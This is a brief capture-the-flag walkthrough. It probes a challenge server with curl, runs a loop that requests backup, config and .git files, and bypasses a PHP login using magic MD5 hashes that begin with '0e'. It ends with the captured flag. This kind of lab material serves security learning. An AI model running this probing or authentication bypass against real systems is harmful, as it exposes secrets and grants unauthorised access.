# Step 1 - Inspect a HTTP Response

curl -i http://34.100.195.217:8084/

# Step 2 – Test the login response

curl -i -X POST \
-d "password=test123" \
http://34.100.195.217:8084/

# Step 3 - for path in \
robots.txt \
sitemap.xml \
index.php \
index.php.bak \
index.php~ \
backup.zip \
backup.tar.gz \
config.php \
config.php.bak \
.git/HEAD
do
    echo "===== $path ====="
    curl -s -i "http://34.100.195.217:8084/$path" | head -n 15
done

# Step 4 - md5("240610708") produces "0e462097431906509019562988736854"

echo -n "240610708" | md5sum
echo -n "QNKCDZO" | md5sum

┌──(vasanthan㉿LAPTOP-BC3RRO3M)-[~/Shaastra]
└─$ echo -n "240610708" | md5sum
echo -n "QNKCDZO" | md5sum
0e462097431906509019562988736854  -
0e830400451993494058024219903391  -

# Step 5 - Next: Test authentication

curl -s -X POST \
-d "password=240610708" \
http://34.100.195.217:8084/

[------Flag:Shaastra{w0w_u_g03_y03r_a45w3r}]


